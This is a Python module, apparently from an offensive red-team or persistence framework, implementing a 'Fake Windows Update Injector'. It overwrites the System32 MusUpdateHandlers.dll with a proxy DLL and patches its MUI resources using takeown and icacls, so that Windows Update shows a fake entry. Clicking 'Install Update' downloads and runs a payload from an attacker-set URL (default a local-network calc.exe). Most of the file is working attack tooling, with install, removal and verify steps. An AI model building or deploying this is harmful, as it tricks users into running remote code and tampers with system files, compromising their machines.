"""Fake Windows Update Injector (MusUpdateHandlers.dll proxy + MUI patch)."""

from __future__ import annotations

import re
import shutil
from pathlib import Path
from typing import Dict, List, Tuple

from ..base import SairentoTechnique
from ...core.models import Param, RemoveFileStep, ShellStep, Step
from ...core.winupdate import (
    DEFAULT_DELAY,
    DEFAULT_SAVE_PATH,
    DEFAULT_STATUS,
    DEFAULT_TITLE,
    PATCHED_MUI,
    cached_build,
    is_url,
)

SYS32 = r"%SystemRoot%\System32"
BACKUP_DLL = SYS32 + r"\MusUpdateHandlers_real.dll"
TARGET_DLL = SYS32 + r"\MusUpdateHandlers.dll"
TARGET_MUI = SYS32 + r"\en-US\MusUpdateHandlers1.dll.mui"
BACKUP_MUI = TARGET_MUI + ".sairento.bak"
MUI_ASSET_NAME = "MusUpdateHandlers1_patched.dll.mui"
URL_RE = re.compile(r"^https?://\S+$", re.IGNORECASE)


class WinUpdateInjectorTechnique(SairentoTechnique):
    id = "win-update-injector"
    name = "Fake Windows Update Injector (DLL proxy)"
    platform = "windows"
    privilege = "admin"
    difficulty = 4
    summary = (
        "Backs up System32\\MusUpdateHandlers.dll and replaces it with a proxy DLL that "
        "injects a fake Windows Update entry; clicking Install Update downloads and runs "
        "the payload. Optionally patches the en-US MUI so the button reads 'Install Update'."
    )
    params = [
        Param(
            "name",
            "Instance name",
            default="winupdate",
            help="Identifier used in generated DLL/script filenames and logs",
            required=True,
            identity=True,
        ),
        Param(
            "payload",
            "Payload URL or local exe",
            default="http://192.168.1.104:8000/calc.exe",
            help="http(s) URL to download & run, or a local executable path already on the target",
            required=True,
        ),
        Param(
            "save_path",
            "Download save path",
            default=DEFAULT_SAVE_PATH,
            help="Where the downloaded payload is saved on the target (URL mode only)",
        ),
        Param("title", "Fake update title", default=DEFAULT_TITLE, help="Title shown in Windows Update"),
        Param("status", "Fake status text", default=DEFAULT_STATUS, help="Status description shown in Windows Update"),
        Param("delay", "Click delay (ms)", default=DEFAULT_DELAY, help="Delay before the fake entry accepts a click"),
        Param(
            "patch_mui",
            "Patch MUI button",
            default="yes",
            help="yes/no - replace en-US MUI so the button reads 'Install Update'",
        ),
        Param(
            "open_settings",
            "Open Settings",
            default="yes",
            help="yes/no - open ms-settings:windowsupdate after deployment",
        ),
        Param(
            "dll_path",
            "Prebuilt proxy DLL",
            default="",
            help="Live install only: path to a DLL built by wugen.py (otherwise it is built automatically)",
        ),
    ]

    # ---------------------------------------------------------- validation
    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        if action != "install":
            return []
        errors: List[str] = []
        payload = (params.get("payload") or "").strip()
        if payload:
            if is_url(payload):
                if not URL_RE.match(payload):
                    errors.append("parameter 'payload' URL must start with http:// or https:// and contain no spaces")
            elif "\n" in payload or "\r" in payload:
                errors.append("parameter 'payload' must be a single URL or local executable path")
        for key in ("title", "status", "save_path"):
            value = params.get(key) or ""
            if "\n" in value or "\r" in value:
                errors.append(f"parameter '{key}' must not contain newlines")
        save_path = (params.get("save_path") or "").strip()
        if payload and is_url(payload) and not save_path:
            errors.append("parameter 'save_path' is required when payload is a URL")
        delay_raw = (params.get("delay") or "").strip()
        if delay_raw:
            try:
                delay = int(delay_raw)
                if delay < 0 or delay > 3_600_000:
                    errors.append("parameter 'delay' must be between 0 and 3600000 milliseconds")
            except ValueError:
                errors.append("parameter 'delay' must be an integer number of milliseconds")
        for key in ("patch_mui", "open_settings"):
            value = (params.get(key) or "").strip().lower()
            if value not in ("yes", "no"):
                errors.append(f"parameter '{key}' must be 'yes' or 'no'")
        return errors

    # ------------------------------------------------------------- helpers
    def dll_filename(self, params: Dict[str, str]) -> str:
        return f"{self.id}_{params.get('name', 'winupdate').strip()}_MusUpdateHandlers.dll"

    def _cache_dir(self, ctx) -> str:
        return str(Path(ctx.state_dir) / "cache" / "win_update")

    def artifacts_for(self, params: Dict[str, str]) -> List[str]:
        names = [self.dll_filename(params)]
        if (params.get("patch_mui") or "yes").lower() == "yes":
            names.append(MUI_ASSET_NAME)
        return names

    # ---------------------------------------------------------- artifacts
    def prepare_artifacts(self, ctx, params: Dict[str, str], out_dir: str) -> Tuple[List[Tuple[str, str]], List[str]]:
        """Build the customized proxy DLL and copy the patched MUI next to the scripts."""
        files: List[Tuple[str, str]] = []
        errors: List[str] = []
        out = Path(out_dir)
        try:
            out.mkdir(parents=True, exist_ok=True)
        except OSError as exc:
            return [], [f"cannot create output directory: {exc}"]
        try:
            built = cached_build(params, self._cache_dir(ctx))
            target = out / self.dll_filename(params)
            shutil.copyfile(built, target)
            files.append(("proxy DLL", str(target)))
        except Exception as exc:  # noqa: BLE001 - surface build errors in CLI/TUI
            errors.append(f"proxy DLL build failed: {exc}")
        if (params.get("patch_mui") or "yes").lower() == "yes":
            try:
                if not PATCHED_MUI.is_file():
                    raise FileNotFoundError(f"bundled MUI not found at {PATCHED_MUI}")
                target_mui = out / MUI_ASSET_NAME
                shutil.copyfile(PATCHED_MUI, target_mui)
                files.append(("patched MUI", str(target_mui)))
            except OSError as exc:
                errors.append(f"patched MUI copy failed: {exc}")
        return files, errors

    # ------------------------------------------------------------- steps
    def _backup_cmd(self, source: str, backup: str) -> str:
        return (
            f'if exist "{backup}" (ver >nul) else (copy /y "{source}" "{backup}" >nul)'
        )

    def install_steps(self, ctx, params: Dict[str, str]) -> List[Step]:
        name = params["name"].strip()
        patch_mui = (params.get("patch_mui") or "yes").strip().lower() == "yes"
        open_settings = (params.get("open_settings") or "yes").strip().lower() == "yes"

        if ctx is not None:
            # Live install on Windows: use a prebuilt DLL or build one now.
            requested = (params.get("dll_path") or "").strip()
            if requested:
                source = Path(ctx.expand(requested))
                if not source.is_file():
                    raise RuntimeError(f"prebuilt proxy DLL not found: {requested}")
                dll_source = str(source)
            else:
                try:
                    dll_source = cached_build(params, self._cache_dir(ctx))
                except Exception as exc:  # noqa: BLE001
                    raise RuntimeError(
                        "could not build MusUpdateHandlers.dll: %s. Generate the script on a host "
                        "with mingw-w64 (or pass -p dll_path=<built dll>)." % exc
                    )
            mui_source = str(PATCHED_MUI)
        else:
            # Script generation: companion files are placed beside the generated .bat.
            dll_source = f"%~dp0{self.dll_filename(params)}"
            mui_source = f"%~dp0{MUI_ASSET_NAME}"

        steps: List[Step] = [
            ShellStep(
                "taskkill /f /im SystemSettings.exe >nul 2>&1",
                "Close Settings to release file locks",
                ignore_error=True,
            ),
            ShellStep(
                self._backup_cmd(TARGET_DLL, BACKUP_DLL),
                "Backup original MusUpdateHandlers.dll",
            ),
            ShellStep(
                f'copy /y "{dll_source}" "{TARGET_DLL}" >nul',
                "Deploy proxy MusUpdateHandlers.dll",
            ),
        ]
        if patch_mui:
            steps.extend(
                [
                    ShellStep(
                        self._backup_cmd(TARGET_MUI, BACKUP_MUI),
                        "Backup original en-US MUI resources",
                    ),
                    ShellStep(
                        f'takeown /f "{TARGET_MUI}" >nul',
                        "Take ownership of MUI file",
                    ),
                    ShellStep(
                        f'icacls "{TARGET_MUI}" /grant Administrators:F >nul',
                        "Grant Administrators full control of MUI file",
                    ),
                    ShellStep(
                        "taskkill /f /im SystemSettings.exe >nul 2>&1",
                        "Close Settings before MUI swap",
                        ignore_error=True,
                    ),
                    ShellStep(
                        f'copy /y "{mui_source}" "{TARGET_MUI}" >nul',
                        "Deploy patched MUI (Install Update label)",
                    ),
                ]
            )
        if open_settings:
            steps.append(
                ShellStep(
                    'start "" ms-settings:windowsupdate',
                    "Open Windows Update settings",
                    ignore_error=True,
                )
            )
        return steps

    def remove_steps(self, ctx, params: Dict[str, str]) -> List[Step]:
        return [
            ShellStep(
                "taskkill /f /im SystemSettings.exe >nul 2>&1",
                "Close Settings to release file locks",
                ignore_error=True,
            ),
            ShellStep(
                f'if exist "{BACKUP_DLL}" (copy /y "{BACKUP_DLL}" "{TARGET_DLL}" >nul) else (ver >nul)',
                "Restore original MusUpdateHandlers.dll",
            ),
            RemoveFileStep(BACKUP_DLL, "Remove DLL backup"),
            ShellStep(
                f'if exist "{BACKUP_MUI}" (copy /y "{BACKUP_MUI}" "{TARGET_MUI}" >nul) else (ver >nul)',
                "Restore original MUI resources",
            ),
            RemoveFileStep(BACKUP_MUI, "Remove MUI backup"),
        ]

    def verify_steps(self, ctx, params: Dict[str, str]) -> List[Step]:
        return [
            ShellStep(
                f'if exist "{BACKUP_DLL}" (exit /b 0) else (exit /b 1)',
                "Check proxy backup marker exists",
            )
        ]
